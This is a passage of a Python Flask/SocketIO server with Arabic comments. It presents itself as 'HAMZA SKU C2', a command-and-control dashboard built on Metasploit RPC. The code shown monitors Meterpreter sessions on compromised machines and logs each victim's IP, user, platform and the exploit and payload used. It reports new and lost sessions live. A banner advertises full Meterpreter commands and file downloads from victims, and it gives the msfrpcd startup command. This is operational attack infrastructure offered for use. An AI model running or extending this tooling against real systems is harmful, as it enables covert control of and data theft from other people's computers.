                                    sessions[sid_str] = old_data.copy()
                                    sessions[sid_str]['id'] = sid_str
                                    sessions[sid_str]['status'] = 'online'
                                    sessions[sid_str]['last_seen'] = datetime.now().strftime('%H:%M:%S')
                                    sessions[sid_str]['reconnected'] = True
                                    
                                    # حذف الجلسة القديمة
                                    del sessions[old_sid]
                                    
                                    old_session_found = True
                                    logger.info(f"🔄 إعادة اتصال الجلسة: {sid_str} (كانت {old_sid}) من {ip}")
                                    break
                            
                            if not old_session_found:
                                # جلسة جديدة تماماً
                                session_data = {
                                    'id': sid_str,
                                    'ip': ip,
                                    'type': info.get('type', 'meterpreter'),
                                    'platform': info.get('platform', 'Unknown'),
                                    'arch': info.get('arch', 'Unknown'),
                                    'user': info.get('username', 'SYSTEM'),
                                    'info': info.get('info', 'No info'),
                                    'via_exploit': info.get('via_exploit', 'Unknown'),
                                    'via_payload': info.get('via_payload', 'Unknown'),
                                    'status': 'online',
                                    'timestamp': current_time,
                                    'last_seen': datetime.now().strftime('%H:%M:%S')
                                }
                                
                                sessions[sid_str] = session_data
                                
                                # إرسال إشعار بجلسة جديدة
                                socketio.emit('new_session', session_data)
                                logger.info(f"🆕 جلسة جديدة: {sid_str} من {ip}")
                        else:
                            # تحديث الجلسة الحالية
                            sessions[sid_str]['status'] = 'online'
                            sessions[sid_str]['last_seen'] = datetime.now().strftime('%H:%M:%S')
                    
                    # التحقق من الجلسات المنقطعة
                    current_ids = set(str(sid) for sid in current_sessions.keys())
                    session_ids = set(sessions.keys())
                    
                    disconnected_sessions = session_ids - current_ids
                    for sid_str in disconnected_sessions:
                        if sid_str in sessions and sessions[sid_str]['status'] == 'online':
                            sessions[sid_str]['status'] = 'offline'
                            sessions[sid_str]['last_seen'] = datetime.now().strftime('%H:%M:%S')
                            
                            # إرسال إشعار بانقطاع الجلسة
                            socketio.emit('session_disconnected', {'id': sid_str})
                            logger.info(f"🔴 جلسة منقطعة: {sid_str}")
                    
                    # إرسال تحديث للجميع
                    online_sessions = [s for s in sessions.values() if s.get('status') == 'online']
                    socketio.emit('sessions_update', {
                        'sessions': online_sessions,
                        'count': len(online_sessions),
                        'timestamp': datetime.now().strftime('%H:%M:%S')
                    })
        
        except Exception as e:
            logger.error(f"❌ خطأ في مراقبة الجلسات: {e}")
        
        time.sleep(1)

def cleanup_old_data():
    """تنظيف البيانات القديمة"""
    while True:
        try:
            current_time = time.time()
            
            # تنظيف الجلسات القديمة (أكثر من 30 دقيقة)
            to_remove = []
            for sid, data in sessions.items():
                if data.get('status') == 'offline' and (current_time - data.get('timestamp', 0)) > 1800:
                    to_remove.append(sid)
            
            for sid in to_remove:
                del sessions[sid]
                logger.info(f"🧹 تنظيف الجلسة القديمة: {sid}")
        
        except Exception as e:
            logger.error(f"❌ خطأ في تنظيف البيانات: {e}")
        
        time.sleep(300)  # كل 5 دقائق

# -----------------------------------------------------------------
# التشغيل الرئيسي
# -----------------------------------------------------------------

if __name__ == '__main__':
    print("""
    ╔══════════════════════════════════════════════════════════╗
    ║       🎯 HAMZA SKU C2 - النسخة المحسنة الممتازة        ║
    ║              Command & Control System v3.0               ║
    ╚══════════════════════════════════════════════════════════╝
    
    [!] تأكد من تشغيل Metasploit RPC أولاً:
        msfrpcd -P <MSF_PASSWORD> -S -a <MSF_HOST>
    
    [!] تشغيل السيرفر:
        python3 server.py
    
    [!] الدخول عبر المتصفح:
        http://localhost:5000
    
    
    [!] المميزات:
        ✓ صفحة الجلسات تعمل 100%
        ✓ أوامر متربيتر كاملة
        ✓ تحميل الملفات الحقيقي
        ✓ تحديث مباشر عبر WebSocket
        ✓ سجل الأوامر والتحميلات
        ✓ واجهة احترافية متطورة
        ✓ تسجيل كامل للنشاطات
    """)
    
    # الاتصال بـ Metasploit
    connect_msf()
    
    # بدء خيط تنظيف البيانات القديمة
    cleanup_thread = threading.Thread(target=cleanup_old_data, daemon=True)
    cleanup_thread.start()
    
    # بدء السيرفر
    try:
        socketio.run(
            app, 
            host=BIND_HOST,
            port=int(os.getenv('PORT', '5000')),
            debug=FLASK_ENV == 'development',
            allow_unsafe_werkzeug=FLASK_ENV == 'development',
            use_reloader=False,
            log_output=True
        )
    except Exception as e:
        logger.error(f"❌ خطأ في بدء السيرفر: {e}")
        print(f"❌ خطأ: {e}")